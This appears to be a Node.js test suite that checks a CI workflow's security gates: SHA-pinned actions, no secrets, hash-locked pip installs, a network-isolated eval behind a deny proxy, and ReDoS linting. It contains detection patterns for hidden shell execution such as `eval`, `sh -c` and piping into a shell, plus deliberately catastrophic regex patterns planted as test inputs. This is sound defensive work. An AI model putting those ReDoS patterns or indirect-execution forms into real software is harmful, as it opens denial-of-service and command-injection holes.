/**
 * Structural validation of `.github/workflows/ci.yml` and the smoke scripts (Task 001-26,
 * TC-UNIT-01). Parses the workflow with `yaml` and asserts the release gates of ARCHITECTURE.md
 * section 10.2: least privilege, SHA-pinned actions, job timeouts, and every required step/flag.
 *
 * Gate commands are matched as WHOLE trimmed lines of `run:` / step `env:` scripts with comment
 * lines removed, so a command that only appears in a comment or as a substring does not count.
 * Steps may not be made non-blocking (`|| true`, `continue-on-error`, `if:`) except an explicit
 * allowlist: `if: always()` on publish/cleanup steps and the advisory base-image digest step.
 */
import assert from 'node:assert/strict';
import { spawnSync } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import { fileURLToPath } from 'node:url';
import YAML from 'yaml';

const REPO = path.resolve(fileURLToPath(new URL('../..', import.meta.url)));
const WORKFLOW = path.join(REPO, '.github', 'workflows', 'ci.yml');
const text = fs.readFileSync(WORKFLOW, 'utf8');
const wf = YAML.parse(text);
const jobs = wf.jobs;

const SHA_RE = /^[0-9a-f]{40}$/;
const stepsOf = (job) => job.steps ?? [];
const scriptsOf = (step) => [step.run ?? '', ...Object.values(step.env ?? {}).map(String)];
/** Trimmed non-empty, non-comment lines of every run/env script of a step or a whole job. */
const linesOfScripts = (scripts) =>
  scripts
    .flatMap((s) => s.split('\n'))
    .map((l) => l.trim())
    .filter((l) => l !== '' && !l.startsWith('#'));
const linesOfStep = (step) => linesOfScripts(scriptsOf(step));
const linesOf = (job) => stepsOf(job).flatMap(linesOfStep);
const usesOf = (job) => stepsOf(job).filter((s) => s.uses).map((s) => s.uses);
const stepNamed = (job, re) => {
  const hits = stepsOf(job).filter((s) => re.test(s.name ?? ''));
  assert.equal(hits.length, 1, `expected exactly one step matching ${re}, got ${hits.length}`);
  return hits[0];
};
const indexOfStep = (job, step) => stepsOf(job).indexOf(step);
/** Whole-line assertion; `re` is anchored automatically. */
function assertLine(lines, re, what = String(re)) {
  const anchored = new RegExp(`^(?:${re.source})$`, re.flags);
  assert.ok(lines.some((l) => anchored.test(l)), `missing whole line: ${what}`);
}
const literal = (s) => new RegExp(s.replace(/[.*+?^${}()|[\]\\]/g, '\\$&'));
const lit = (job, s) => assertLine(linesOf(job), literal(s), s);

test('workflow parses and defines the gate jobs', () => {
  assert.equal(wf.name, 'ci');
  for (const j of ['schemas-assets', 'typescript', 'python', 'unicode', 'lint-rules', 'parity', 'advisories', 'offline-eval', 'container']) {
    assert.ok(jobs[j], `missing job ${j}`);
  }
});

test('least privilege, bash -eo pipefail, concurrency, no secrets / pull_request_target', () => {
  assert.deepEqual(wf.permissions, { contents: 'read' });
  for (const [name, job] of Object.entries(jobs)) {
    assert.equal(job.permissions, undefined, `job ${name} must not widen permissions`);
    assert.equal(job.if, undefined, `job ${name} must not be conditional`);
  }
  assert.equal(wf.defaults?.run?.shell, 'bash', 'defaults.run.shell must be bash (-eo pipefail)');
  assert.ok(wf.concurrency?.group, 'concurrency group required');
  assert.match(String(wf.concurrency['cancel-in-progress']), /github\.event_name == 'pull_request'/, 'cancel only superseded PR runs');
  assert.ok(!('pull_request_target' in (wf.on ?? {})), 'pull_request_target is forbidden');
  assert.ok(!/secrets[.[]/.test(text), 'workflow must not use secrets');
  assert.equal(String(wf.env.CI), 'true');
  for (const [name, job] of Object.entries(jobs)) {
    assert.ok(!('CI' in (job.env ?? {})), `job ${name} must not override CI`);
  }
});

test('every job has a timeout and every action is pinned by full commit SHA (no floating tags)', () => {
  for (const [name, job] of Object.entries(jobs)) {
    assert.ok(Number.isInteger(job['timeout-minutes']) && job['timeout-minutes'] > 0, `job ${name}: timeout-minutes`);
    for (const u of usesOf(job)) {
      const [, ref] = u.split('@');
      assert.ok(SHA_RE.test(ref ?? ''), `job ${name}: ${u} must be pinned by a full 40-hex commit SHA`);
    }
    for (const s of stepsOf(job).filter((x) => x.uses?.startsWith('actions/checkout@'))) {
      assert.equal(s.with?.['persist-credentials'], false, `job ${name}: checkout must not persist credentials`);
    }
  }
  const all = Object.values(jobs).flatMap(usesOf);
  for (const a of ['actions/checkout', 'actions/setup-node', 'actions/setup-python', 'actions/upload-artifact']) {
    assert.ok(all.some((u) => u.startsWith(`${a}@`)), `${a} not used`);
  }
});

test('no gate step is made non-blocking; only the allowlisted always()/advisory steps are conditional', () => {
  assert.deepEqual(wf.defaults, { run: { shell: 'bash' } }, 'workflow defaults must be exactly run.shell=bash');
  for (const [jn, job] of Object.entries(jobs)) {
    assert.ok(!('continue-on-error' in job), `${jn}: job-level continue-on-error is forbidden`);
    assert.ok(!('defaults' in job), `${jn}: job-level defaults (shell override) are forbidden`);
    assert.ok(!('exclude' in (job.strategy?.matrix ?? {})), `${jn}: strategy.matrix.exclude is forbidden`);
    assert.ok(!('shell' in (job.defaults?.run ?? {})), `${jn}: shell override`);
    for (const step of stepsOf(job)) {
      assert.ok(!('shell' in step), `${jn}: step-level shell: is forbidden (bash -eo pipefail only)`);
    }
    for (const step of stepsOf(job)) {
      const label = `${jn}: ${step.name ?? step.uses ?? step.run?.split('\n')[0]}`;
      for (const line of scriptsOf(step).flatMap((s) => s.split('\n'))) {
        if (line.trim().startsWith('#')) continue;
        assert.ok(!/\|\|\s*(true|:|exit\s+0)\b/.test(line), `${label}: swallowing failures with "|| true" is forbidden`);
        assert.ok(!/\bset \+e\b/.test(line), `${label}: set +e is forbidden`);
      }
      if ('continue-on-error' in step) {
        assert.match(step.name ?? '', /^Base-image digest freshness/, `${label}: continue-on-error is not allowed`);
      }
      if ('if' in step) {
        assert.equal(String(step.if), 'always()', `${label}: only if: always() is allowed`);
        const ok = step.uses?.startsWith('actions/upload-artifact@') || /summary|^Stop |^Dump /i.test(step.name ?? '');
        assert.ok(ok, `${label}: if: always() only on publish/cleanup steps`);
      }
      // Untrusted event data must never reach a shell; only matrix values may be interpolated.
      for (const m of (step.run ?? '').matchAll(/\$\{\{\s*([^}]*?)\s*\}\}/g)) {
        assert.match(m[1], /^matrix\./, `${label}: \${{ ${m[1]} }} inside run: is forbidden`);
      }
      assert.ok(!/\$\{\{\s*github\.(event|head_ref)/.test(step.run ?? ''), `${label}: github.event/head_ref in run:`);
    }
  }
});

test('gate 1: schemas, asset pins, default-v1 without stop (the check is executed against mutants)', () => {
  const job = jobs['schemas-assets'];
  lit(job, 'npm ci --ignore-scripts');
  lit(job, 'npm run build');
  lit(job, 'node --test ts/test/schemas.test.mjs ts/test/assets.test.mjs');
  const step = stepNamed(job, /^default-v1 policy contains no stop action/);
  const run = (policyText) => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-nostop-'));
    try {
      fs.mkdirSync(path.join(tmp, 'assets', 'policies'), { recursive: true });
      fs.writeFileSync(path.join(tmp, 'assets', 'policies', 'default-v1.yaml'), policyText);
      return spawnSync('bash', ['-eo', 'pipefail', '-c', step.run], {
        cwd: tmp,
        encoding: 'utf8',
        env: { ...process.env, NODE_PATH: path.join(REPO, 'node_modules') },
      });
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  };
  const real = fs.readFileSync(path.join(REPO, 'assets', 'policies', 'default-v1.yaml'), 'utf8');
  const ok = run(real);
  assert.equal(ok.status, 0, ok.stderr);
  assert.notEqual(run(real.replace('critical: mark', 'critical: stop')).status, 0, 'a stop action must fail the step');
  assert.notEqual(run(`${real}\nextra:\n  stop: true\n`).status, 0, 'a stop key must fail the step');
  const pins = stepNamed(job, /^verifyAssetPins/);
  assert.match(pins.run, /verifyAssetPins\(\)/);
});

test('gate 2: Node 22 + 24, ignore-scripts install + single build, npm test with CI + INGUARD_PYTHON, TS smoke', () => {
  const job = jobs.typescript;
  assert.deepEqual(job.strategy.matrix.node.map(String), ['22', '24']);
  for (const l of ['npm ci --ignore-scripts', 'npm run build', 'npm test', 'npm ci --prefix eval --ignore-scripts', 'npm --prefix eval run patch', 'bash scripts/smoke-install-ts.sh', ".venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .", 'echo "INGUARD_PYTHON=$GITHUB_WORKSPACE/.venv/bin/python" >> "$GITHUB_ENV"']) {
    lit(job, l);
  }
  const l = linesOf(job);
  assert.ok(l.indexOf('npm ci --prefix eval --ignore-scripts') < l.indexOf('npm test'), 'eval/node_modules must exist before npm test');
  const co = stepsOf(job).find((s) => s.uses?.startsWith('actions/checkout@'));
  assert.equal(co.with['fetch-depth'], 0, 'git+file:// smoke needs the full history');
  assert.ok(!linesOf(job).some((x) => /INGUARD_SMOKE_SKIP_GIT/.test(x)), 'CI must not skip the git+file path');
});

/** Gate 3 keeps the CI-only Python smoke wired: a step that runs the script with the venv interpreter. */
function assertSmokeWired(job) {
  assertLine(linesOf(job), literal('bash scripts/smoke-install-py.sh'), 'bash scripts/smoke-install-py.sh');
  const smoke = stepsOf(job).find((s) => s.run?.trim() === 'bash scripts/smoke-install-py.sh');
  assert.ok(smoke, 'gate 3 must run scripts/smoke-install-py.sh in its own step');
  assert.equal(smoke.env?.PYTHON, '${{ github.workspace }}/.venv/bin/python');
}

test('gate 3: Python 3.12 + 3.14, pytest, smoke builds sdist+wheel, unicode divergence (dump even on failure)', () => {
  const job = jobs.python;
  const versions = job.strategy.matrix.python.map(String);
  assert.ok(versions.includes('3.12') && versions.includes('3.14'));
  lit(job, ".venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .");
  lit(job, '.venv/bin/python -m pytest -q');
  assertSmokeWired(job);
  assert.ok(!linesOf(job).some((x) => /--outdir\s+"?\.?\/?dist\b/.test(x)), 'never build into ./dist');

  const u = jobs.unicode;
  assertLine(linesOf(u), /PYTHON="\$\(command -v python\)" node ts\/scripts\/unicode-divergence\.mjs --check/);
  const dump = stepNamed(u, /^Dump the Python table/);
  assertLine(linesOfStep(dump), /PROG="\$\(node ts\/scripts\/unicode-divergence\.mjs --dump-python\)"/);
  assertLine(linesOfStep(dump), /python -I -c "\$PROG" > "\$RUNNER_TEMP\/py-\$\{\{ matrix\.python \}\}-unicode\.txt"/);
  assert.ok(!dump.run.includes('-c "$(node'), 'the dump program must be captured first so a node failure fails the step');
  assert.equal(dump.if, 'always()', 'dump must run when --check fails');
  const checkIdx = indexOfStep(u, stepNamed(u, /^Fail on any Node\/Python divergence/));
  const dumpIdx = indexOfStep(u, dump);
  const upIdx = stepsOf(u).findIndex((s) => s.uses?.startsWith('actions/upload-artifact@'));
  assert.ok(checkIdx < dumpIdx && dumpIdx < upIdx);
  assert.equal(stepsOf(u)[upIdx].if, 'always()', 'dump upload must run when --check fails');
  assert.ok(u.strategy.matrix.include.some((m) => String(m.python) === '3.12' && String(m.node) === '22'));
  assert.ok(u.strategy.matrix.include.some((m) => String(m.python) === '3.12' && String(m.node) === '24'));
});

test('gate 4: dual-runtime lintRulePack steps pass on the real rules and fail on a planted bad rule', () => {
  const job = jobs['lint-rules'];
  const tsStep = stepNamed(job, /^lintRulePack over assets\/rules \(TypeScript\)/);
  const pyStep = stepNamed(job, /^lint_rule_pack over assets\/rules \(Python\)/);
  assert.match(tsStep.run, /import \{ loadRulePack, lintRulePack \} from '\.\/dist\/esm\/rules\/index\.js'/);
  assert.match(pyStep.run, /from inguard\.rules import load_rule_pack, lint_rule_pack/);
  assert.ok(fs.existsSync(path.join(REPO, 'dist', 'esm', 'rules', 'index.js')), 'run `npm run build` first');
  const PY = process.env.INGUARD_PYTHON ?? path.join(REPO, '.venv', 'bin', 'python');
  assert.ok(fs.existsSync(PY), `no Python interpreter for the lint step (${PY}); set INGUARD_PYTHON`);

  const realRules = path.join(REPO, 'assets', 'rules');
  const runStep = (step, rulesDir) => {
    const tmp = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-lint-'));
    try {
      fs.cpSync(rulesDir, path.join(tmp, 'assets', 'rules'), { recursive: true });
      fs.symlinkSync(path.join(REPO, 'dist'), path.join(tmp, 'dist'));
      return spawnSync('bash', ['-eo', 'pipefail', '-c', step.run.replaceAll('.venv/bin/python', PY)], {
        cwd: tmp,
        encoding: 'utf8',
        env: { ...process.env, NODE_PATH: path.join(REPO, 'node_modules'), PYTHONPATH: path.join(REPO, 'python') },
      });
    } finally {
      fs.rmSync(tmp, { recursive: true, force: true });
    }
  };
  // Two planted rules: (1) one the loader rejects (nested quantifier in the RU pack); (2) one that
  // loads but fails only lintRulePack's ReDoS probe (corpus/rules.json `probe-only-chains-5`, EN
  // pack) - this kills a step that drops the `!ok` check or loads without linting.
  const PLANTS = [
    ['loader-rejected', 'ru-core.yaml', "(?:x+x+)+y"],
    ['lint-only', 'en-core.yaml', 'a{0,32}a{0,32}bca{0,32}a{0,32}bca{0,32}a{0,32}bca{0,32}a{0,32}bca{0,32}a{0,32}bcz'],
  ];
  for (const [label, step] of [['ts', tsStep], ['py', pyStep]]) {
    const ok = runStep(step, realRules);
    assert.equal(ok.status, 0, `${label} lint step must pass on the real rules: ${ok.stdout}${ok.stderr}`);
  }
  for (const [plant, file, pattern] of PLANTS) {
    const bad = fs.mkdtempSync(path.join(os.tmpdir(), 'ci-badrules-'));
    try {
      fs.cpSync(realRules, bad, { recursive: true });
      fs.appendFileSync(
        path.join(bad, file),
        `\n  - id: "planted-bad"\n    family: "override"\n    description: "planted"\n    pattern: '${pattern}'\n`,
      );
      for (const [label, step] of [['ts', tsStep], ['py', pyStep]]) {
        const ko = runStep(step, bad);
        assert.notEqual(ko.status, 0, `${label} lint step must FAIL on a planted ${plant} rule: ${ko.stdout}${ko.stderr}`);
      }
    } finally {
      fs.rmSync(bad, { recursive: true, force: true });
    }
  }
});

const PROJECT_FORM = '--no-deps --no-index --no-build-isolation';

test('C-1: every venv gets the hash-pinned pip first; python -m build is --no-isolation', () => {
  const lock = fs.readFileSync(path.join(REPO, 'scripts', 'requirements-pip.lock'), 'utf8');
  assert.match(lock, /^pip==\d+\.\d+(\.\d+)? --hash=sha256:[0-9a-f]{64}$/m);
  const LOCK_ARGS = '--require-hashes --only-binary=:all: -r scripts/requirements-pip.lock';
  for (const [jn, job] of Object.entries(jobs)) {
    const lines = linesOf(job);
    const created = new Map(); // venv dir -> index of its lock line
    lines.forEach((line, i) => {
      const v = /^python -m venv (\S+)$/.exec(line);
      if (v) {
        const dir = v[1].replace(/^"|"$/g, '');
        const bin = v[1].endsWith('"') ? `${v[1].slice(0, -1)}/bin/python"` : `${v[1]}/bin/python`;
        assert.equal(lines[i + 1], `${bin} -m pip install ${LOCK_ARGS}`, `${jn}: venv ${dir} must install requirements-pip.lock before any other pip use`);
        created.set(v[1], i + 1);
      }
      assert.ok(!/(^|\s)python3? -m pip\b|^pip3? /.test(line), `${jn}: pip must run from a venv interpreter, got: ${line}`);
      const use = /^("?[^\s"]+"?)\/bin\/python"? -m pip install (?!--require-hashes)/.exec(line) ?? /^("?[^\s]+?)\/bin\/python"? -m pip install (?!--require-hashes)/.exec(line);
      if (use) {
        const key = [...created.keys()].find((k) => line.startsWith(`${k.replace(/"$/, '')}/bin/python`));
        assert.ok(key !== undefined && created.get(key) < i, `${jn}: pip install before the pip lock in its venv: ${line}`);
      }
      if (/-m build\b/.test(line)) assert.match(line, /--no-isolation/, `${jn}: python -m build must be --no-isolation`);
      assert.ok(!/\bpipx?\s+install\b/.test(line) || /-m pip install/.test(line), `${jn}: bare pip install`);
    });
    assert.ok(created.size > 0 || !lines.some((l) => /-m pip /.test(l)), `${jn}: pip used without a created venv`);
  }

  const sh = fs.readFileSync(path.join(REPO, 'scripts', 'smoke-install-py.sh'), 'utf8');
  const code = sh.split('\n').map((l) => l.trim()).filter((l) => l !== '' && !l.startsWith('#'));
  assert.ok(code.includes('PIP_LOCK="$REPO_ROOT/scripts/requirements-pip.lock"'));
  assert.ok(code.includes('BUILD_LOCK="$REPO_ROOT/docker/requirements-build.lock"'));
  let venvs = 0;
  code.forEach((line, i) => {
    const v = /^"\$PY" -m venv ("\$[A-Za-z_]+")$/.exec(line);
    if (!v) return;
    venvs += 1;
    const next = code[i + 1];
    const bin = `${v[1].slice(0, -1)}/bin/python"`;
    assert.ok(next.startsWith(`${bin} -m pip install `) && next.includes('--require-hashes --only-binary=:all: -r "$PIP_LOCK"'), `venv ${v[1]} must be followed by the pip-lock install, got: ${next}`);
  });
  assert.ok(venvs >= 2, 'build venv and install venv(s) expected');
  const buildIdx = code.findIndex((l) => /-m build\b/.test(l));
  assert.ok(buildIdx > 0 && code[buildIdx].includes('--no-isolation'), 'smoke build must be --no-isolation');
  assert.ok(code.slice(0, buildIdx).some((l) => l.includes('--require-hashes --only-binary=:all: -r "$BUILD_LOCK"')), 'hash-locked build toolchain must precede the build');
  assert.ok(!code.some((l) => /-m pip install/.test(l) && !l.includes('--require-hashes') && !l.includes(PROJECT_FORM)), 'only the project install may skip --require-hashes (and then it is the project form)');
});

test('gate 5: parity on Python 3.12 and 3.14 against a live synthetic sidecar, latency telemetry asserted', () => {
  const job = jobs.parity;
  const versions = job.strategy.matrix.python.map(String);
  assert.ok(versions.includes('3.12') && versions.includes('3.14'));
  const setupPy = stepsOf(job).find((s) => s.uses?.startsWith('actions/setup-python@'));
  assert.equal(setupPy.with['python-version'], '${{ matrix.python }}');
  const l = linesOf(job);
  assertLine(l, /echo "INGUARD_PYTHON=\$GITHUB_WORKSPACE\/\.venv\/bin\/python" >> "\$GITHUB_ENV"/);
  assertLine(l, /node scripts\/run-parity\.mjs \| tee "\$RUNNER_TEMP\/parity\/parity-output\.txt"/);
  const fixture = stepNamed(job, /^Build the synthetic ONNX fixture/);
  assert.match(fixture.run, /make_synthetic_onnx import build_synthetic_model_dir/);
  assertLine(linesOfStep(fixture), /PYTHONPATH=python\/tests\/synthetic \.venv\/bin\/python - "\$RUNNER_TEMP\/sidecar-model" "\$GITHUB_ENV" <<'PYEOF'/);
  for (const v of ['INGUARD_MODEL_DIR', 'INGUARD_MODEL_SHA256', 'INGUARD_TOKENIZER_SHA256', 'INGUARD_SIDECAR_URL']) {
    assert.ok(fixture.run.includes(`${v}=`), `fixture step must export ${v}`);
  }
  const start = stepNamed(job, /^Start the sidecar/);
  assert.match(start.run, /\.venv\/bin\/python -m inguard\.sidecar --host 127\.0\.0\.1 --port "\$INGUARD_SIDECAR_PORT"/);
  assert.match(start.run, /curl -fsS .*\/healthz/);
  assert.match(start.run, /seq 1 60\)/, 'healthz wait must be bounded');
  const gate = stepNamed(job, /^Parity gate/);
  const assertStep = stepNamed(job, /^Assert per-window sidecar latency/);
  const stop = stepNamed(job, /^Stop the sidecar/);
  assert.match(assertStep.run, /t\.sidecar && t\.sidecar\.latencies_ms/);
  assert.match(assertStep.run, /process\.exit\(1\)/);
  assert.equal(stop.if, 'always()');
  assert.match(stop.run, /kill -INT/);
  const idx = (s) => indexOfStep(job, s);
  assert.ok(idx(fixture) < idx(start) && idx(start) < idx(gate) && idx(gate) < idx(assertStep) && idx(assertStep) < idx(stop));
  const summary = stepNamed(job, /^Publish telemetry as job summary/);
  assert.equal(summary.if, 'always()');
  assert.match(summary.run, /GITHUB_STEP_SUMMARY/);
  const up = stepsOf(job).find((s) => s.uses?.startsWith('actions/upload-artifact@'));
  assert.equal(up.if, 'always()');
  assert.match(up.with.name, /\$\{\{ matrix\.python \}\}/, 'artifact names must be unique per matrix leg');
});

test('gate 7: offline promptfoo in docker --network=none behind the deny proxy', () => {
  const job = jobs['offline-eval'];
  const l = linesOf(job);
  assertLine(l, /npm ci --prefix eval --ignore-scripts/);
  assertLine(l, /npm --prefix eval run patch/);
  assertLine(l, /node eval\/make-baseline\.mjs --check \| tee "\$RUNNER_TEMP\/baseline\/make-baseline-check\.txt"/);
  assert.ok(l.indexOf('npm --prefix eval run patch') < l.findIndex((x) => x.startsWith('docker run ')), 'patch before docker run');

  const dockerStep = stepsOf(job).find((s) => s.run?.includes('docker run '));
  const dl = linesOfStep(dockerStep);
  assertLine(dl, /docker run --rm --network=none --read-only --tmpfs \/tmp \\/);
  assertLine(dl, /--cap-drop=ALL --security-opt=no-new-privileges \\/);
  assertLine(dl, /-v "\$GITHUB_WORKSPACE:\/work:ro" \\/);
  assertLine(dl, /-v "\$GITHUB_WORKSPACE\/eval\/node_modules:\/work\/eval\/node_modules:ro" \\/);
  assertLine(dl, /-e PF_SCRIPT \\/);
  assertLine(dl, /-e NODE_USE_ENV_PROXY=1 \\/);
  for (const v of ['PROMPTFOO_DISABLE_TELEMETRY=1', 'PROMPTFOO_DISABLE_REMOTE_GENERATION=true', 'PROMPTFOO_DISABLE_UPDATE=1', 'PROMPTFOO_DISABLE_SHARING=1']) {
    assertLine(dl, literal(`-e ${v} \\`));
  }
  assertLine(dl, /"\$NODE_IMAGE" bash -c 'eval "\$PF_SCRIPT"'/);
  assert.ok(!dl.some((x) => /--privileged|--network=host|--network=bridge/.test(x)));

  const pf = linesOfScripts([dockerStep.env.PF_SCRIPT]);
  assertLine(pf, /set -euo pipefail/);
  assertLine(pf, /node eval\/deny-proxy\.mjs --log "\$INGUARD_OUT\/deny\.log" > \/tmp\/deny-proxy\.out &/);
  assertLine(pf, /export HTTP_PROXY="http:\/\/127\.0\.0\.1:\$PORT" HTTPS_PROXY="http:\/\/127\.0\.0\.1:\$PORT"/);
  assertLine(pf, /"\$PF" eval -c eval\/promptfooconfig\.yaml --no-cache -o "\$INGUARD_OUT\/smoke\.json"/);
  assertLine(pf, /ROWS="\$\(grep -c \. corpus\/smoke_dataset\.jsonl\)"/);
  assert.match(pf.join('\n'), /s\.successes !== rows \|\| s\.failures !== 0 \|\| s\.errors !== 0/);
  assertLine(pf, /"\$PF" eval -c eval\/promptfoo-empty-fixture\.yaml --no-cache -o "\$INGUARD_OUT\/empty\.json" \|\| rc=\$\?/);
  assertLine(pf, /\[ "\$rc" -eq 100 \] \|\| \{ echo "empty fixture exited \$rc, expected 100" >&2; exit 1; \}/);
  assert.match(pf.join('\n'), /s\.errors !== 14 \|\| s\.successes !== 1/);
  assertLine(pf, /kill -TERM "\$PROXY_PID"/);
  assertLine(pf, /wait "\$PROXY_PID" \|\| rc=\$\?/);
  assertLine(pf, /node eval\/deny-proxy\.mjs --check-log "\$INGUARD_OUT\/deny\.log"/);
  const order = ['promptfooconfig.yaml', 'promptfoo-empty-fixture.yaml', 'kill -TERM', 'wait "$PROXY_PID"', '--check-log'].map((k) => pf.findIndex((x) => x.includes(k)));
  assert.deepEqual(order, [...order].sort((a, b) => a - b));

  const host = stepNamed(job, /^Re-judge the saved deny-proxy log on the host/);
  assertLine(linesOfStep(host), /node eval\/deny-proxy\.mjs --check-log "\$RUNNER_TEMP\/pf-out\/deny\.log"/);
  assert.ok(indexOfStep(job, host) > indexOfStep(job, dockerStep));

  const image = job.env.NODE_IMAGE;
  assert.match(image, /^node:[0-9.]+-[a-z0-9-]+@sha256:[0-9a-f]{64}$/);
  const hostNode = stepsOf(job).find((s) => s.uses?.startsWith('actions/setup-node@')).with['node-version'];
  assert.ok(image.startsWith(`node:${hostNode}-`), 'container node must equal the host node that ran npm ci');
  const bsum = stepNamed(job, /^Publish make-baseline summary/);
  assert.match(bsum.run, /GITHUB_STEP_SUMMARY/);
});

test('gate 8 installs the dev lock of Python 3.12, the project in the project form', () => {
  const l = linesOf(jobs.container);
  assertLine(l, /\.venv\/bin\/python -m pip install --require-hashes --only-binary=:all: -r ci\/locks\/dev-cp312\.lock/);
  assertLine(l, literal('.venv/bin/python -m pip install --no-deps --no-index --no-build-isolation -e .'));
});

test('gate 8: sidecar container smoke with base-image digest note', () => {
  const job = jobs.container;
  lit(job, 'bash docker/test-sidecar-container.sh');
  const drift = stepNamed(job, /^Base-image digest freshness/);
  assert.equal(drift['continue-on-error'], true);
  assert.match(drift.run, /PYTHON_IMAGE/);
  assert.match(drift.run, /::warning/);
  const smoke = stepNamed(job, /^Build and run the hardened sidecar container smoke/);
  assert.equal(smoke['continue-on-error'], undefined);
});

test('gate 8 script: the fixture is built from the synthetic package path (Task 002-19)', () => {
  const sh = fs.readFileSync(path.join(REPO, 'docker', 'test-sidecar-container.sh'), 'utf8');
  const lines = sh.split('\n').map((l) => l.trim()).filter((l) => l !== '' && !l.startsWith('#'));
  assertLine(lines, /PYTHONPATH="\$REPO_ROOT\/python\/tests\/synthetic" "\$PY" - "\$WORK_DIR\/model" <<'PYEOF'/);
});

// ---- Task 002-25 (AC-1.2, AC-1.3, AC-1.6): every installer call reads a committed hash lock ------
// Scripts (every step `run:` of ci.yml, and scripts/smoke-install-py.sh) are parsed the way bash reads
// them, not as substrings: heredoc bodies end only on the exact terminator line (`<<`: the untrimmed
// line; `<<-`: after leading tabs; `\TAG`, 'TAG', "TAG" and partly quoted delimiters are recognised),
// whole-line comments are dropped, a trailing backslash joins the next line. Then:
//  - a line that calls an installer (`-m pip`, `pip install|download|wheel`, `pipx`, `uv`/`uvx`,
//    `ensurepip`, `get-pip`) must be exactly `<python> -m pip install --require-hashes --only-binary=:all:
//    -r <lock>` with a committed lock that exists, or the project form `--no-deps --no-index
//    --no-build-isolation` with `-e .`, `.` or `"$target"` after the venv's pip lock, env lock and
//    `requirements-build.lock`; every other installer line, and any installer line inside a heredoc body, fails;
//  - a script that holds an installer call may not use backslash continuations or a quote that stays open
//    across lines (the parser would see a different command than bash), and no script may hide commands
//    behind `eval` / `sh -c` (gate 7 `offline-eval` is the one allowlisted job);
//  - installer words anywhere in the workflow outside a step `run:` (matrix values, job / workflow / step
//    `env`, `with`), a `pip-version` key (an unhashed pip upgrade by setup-python), and a script line that
//    starts with a `${{ }}` expression fail; `${{ matrix.lock }}` is accepted only as a path fragment of `-r`;
//  - a comment satisfies nothing and a trailing comment makes the line an unrecognised form.
const HASHED_HEAD = ['--require-hashes', '--only-binary=:all:', '-r'];
const PROJECT_HEAD = PROJECT_FORM.split(' ');
const PROJECT_TARGETS = ['-e .', '.', '"$target"'];
const ALLOWED_LOCK = /^(?:scripts\/requirements-pip\.lock|docker\/requirements-[a-z0-9-]+\.lock|ci\/locks\/[a-z0-9-]+\.lock)$/;
const PIP_LOCK_PATH = 'scripts/requirements-pip.lock';
const BUILD_LOCK_PATH = 'docker/requirements-build.lock';
const INSTALLER_RE = /-m\s+pip3?(?![\w-])|(?:^|[\s;&|('"`])pip3?\s+(?:install|download|wheel)\b|\bpipx\b|\buvx?\b|\bensurepip\b|\bget-pip\b|\beasy_install\b/;
const INDIRECT_RE = /(?:^|[\s;&|('"`])eval\s+["'$(]|(?:^|[\s;&|('"`])(?:ba|z|da|k)?sh\s+-[cs]\b|\|\s*(?:\S*\/)?(?:ba|z|da|k)?sh(?:\s|$)|(?:^|[\s;&|(])source\s/;
const lockExists = (rel) => fs.existsSync(path.join(REPO, rel));

/** Delimiters of every `<<` / `<<-` heredoc opened on one command line. */
function heredocDelims(line) {
  const out = [];
  for (const m of stripComment(line).matchAll(/(?<!<)<<(?!<)(-?)\s*((?:\$'[^']*'|\$"[^"]*"|[^\s<>|&;()'"\\$`]|\\.|'[^']*'|"[^"]*")+)/g)) {
    out.push({ strip: m[1] === '-', tag: m[2].replace(/\$(?=['"])/g, '').replace(/\\(.)|'([^']*)'|"([^"]*)"/g, (_, a, b, c) => a ?? b ?? c) });
  }
  return out;
}

/** The line up to a comment (`#` at a word start outside quotes). */
function stripComment(line) {
  let q = null;
  for (let k = 0; k < line.length; k += 1) {
    const c = line[k];
    if (q === null) {
      if (c === '\\') k += 1;
      else if (c === "'" || c === '"') q = c;
      else if (c === '$' && line[k + 1] === "'") { q = 'a'; k += 1; }
      else if (c === '#' && (k === 0 || /[\s;&|(]/.test(line[k - 1]))) return line.slice(0, k);
    } else if (q === '"' || q === 'a') {
      if (c === '\\') k += 1;
      else if (c === (q === 'a' ? "'" : '"')) q = null;
    } else if (c === "'") q = null;
  }
  return line;
}

/** Simple commands of one logical line as words with quotes and backslashes removed (`;`, `&`, `|` end a command). */
function simpleCommands(line) {
  const cmds = [];
  let words = [];
  let cur = '';
  let has = false;
  let q = null;
  const endWord = () => { if (has) words.push(cur); cur = ''; has = false; };
  const endCmd = () => { endWord(); if (words.length) cmds.push(words); words = []; };
  for (let k = 0; k < line.length; k += 1) {
    const c = line[k];
    if (q === "'") { if (c === "'") q = null; else cur += c; continue; }
    if (q === '"' || q === 'a') {
      if (c === '\\') cur += line[(k += 1)] ?? '';
      else if (c === (q === 'a' ? "'" : '"')) q = null;
      else cur += c;
      continue;
    }
    if (c === '\\') { cur += line[(k += 1)] ?? ''; has = true; }
    else if (c === "'" || c === '"') { q = c; has = true; }
    else if (c === '$' && line[k + 1] === "'") { q = 'a'; has = true; k += 1; }
    else if (c === '#' && !has) break;
    else if (/\s/.test(c)) endWord();
    else if (c === ';' || c === '|' || c === '&') endCmd();
    else { cur += c; has = true; }
  }
  endCmd();
  return cmds;
}
const baseName = (w) => w.split('/').pop();
/** Words of a command without leading assignments and transparent wrappers. */
function commandWords(words) {
  const w = [...words];
  while (w.length > 0 && (/^[A-Za-z_]\w*=/.test(w[0]) || ['env', 'sudo', 'time', 'nohup', 'command', 'nice', '!', '(', '{'].includes(w[0]))) w.shift();
  if (w.length > 0) w[0] = w[0].replace(/^[({]+/, '');
  return w;
}
/** Does a simple command run pip (by script name or `-m pip`, any quoting), pipx, uv, ensurepip or get-pip? */
function commandIsInstaller(words) {
  const w = commandWords(words);
  if (w.length === 0) return false;
  if (/^(?:pip(?:3(?:\.\d+)?)?|pipx|uvx?|get-pip(?:\.py)?|easy_install)$/.test(baseName(w[0]))) return true;
  return w.some((x, i) => (/^-[A-Za-z]*m$/.test(x) && /^(?:pip(?:3(?:\.\d+)?)?|pipx|ensurepip|uv)$/.test(baseName(w[i + 1] ?? ''))) || /^-[A-Za-z]*mpip(?:3(?:\.\d+)?)?$/.test(x));
}
const callsInstaller = (text) => INSTALLER_RE.test(text) || simpleCommands(text).some(commandIsInstaller);
